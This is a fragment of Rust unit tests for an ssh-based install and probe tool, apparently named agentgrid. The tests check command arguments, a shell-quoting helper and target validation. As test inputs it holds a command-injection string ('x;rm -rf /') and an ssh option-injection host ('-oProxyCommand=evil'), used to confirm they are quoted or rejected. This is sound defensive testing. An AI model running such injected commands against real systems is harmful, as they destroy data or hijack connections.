        // `install()` that never sent them would be worthless.
        assert!(
            argv.contains("mkdir -p /var/lib/agentgrid"),
            "mkdir step missing from ssh argv:\n{argv}"
        );
        assert!(
            argv.contains("chmod 600 /var/lib/agentgrid/agentgrid.env"),
            "env file must be 0600 before the daemon starts:\n{argv}"
        );
        assert_eq!(
            argv.lines().filter(|l| l.starts_with("scp ")).count(),
            2,
            "one scp for the binary, one for the env file:\n{argv}"
        );
        assert!(
            argv.contains("-o CertificateFile=/home/op/.ssh/id_ed25519-cert.pub"),
            "the certificate must reach every ssh/scp child, not just argv():\n{argv}"
        );
    }

    /// The probe's arguments are URLs and `host:port`, so they mostly need no
    /// quoting — but `?` and `&` in a query string are shell operators, and a
    /// quote that ends the argument early turns a check into a second command.
    #[test]
    fn sh_quote_quotes_only_what_needs_it() {
        assert_eq!(sh_quote("http://node-a:7900"), "http://node-a:7900");
        assert_eq!(sh_quote("10.0.0.1:5432"), "10.0.0.1:5432");
        assert_eq!(sh_quote("a b"), "'a b'");
        assert_eq!(sh_quote("x;rm -rf /"), "'x;rm -rf /'");
        assert_eq!(sh_quote("https://cp/x?a=1&b=2"), "'https://cp/x?a=1&b=2'");
        assert_eq!(sh_quote("it's"), "'it'\\''s'");
        assert_eq!(sh_quote(""), "''");
    }

    /// The probe reuses the install's guards: the same ssh, the same key, the
    /// same certificate rules. A certificate without its key is not a valid
    /// target for either.
    #[test]
    fn probe_targets_are_validated_like_installs() {
        let mut t = target();
        t.host = "-oProxyCommand=evil".into();
        assert!(validate_target(&t).is_err());
        let mut t = target();
        t.ssh_cert = Some("/k/cert.pub".into());
        assert!(
            validate_target(&t).is_err(),
            "a certificate needs the private key it was signed for"
        );
        let mut t = target();
        t.ssh_cert = Some("/k/cert.pub".into());
        t.ssh_key = Some("/k/id".into());
        assert!(validate_target(&t).is_ok());
    }
}
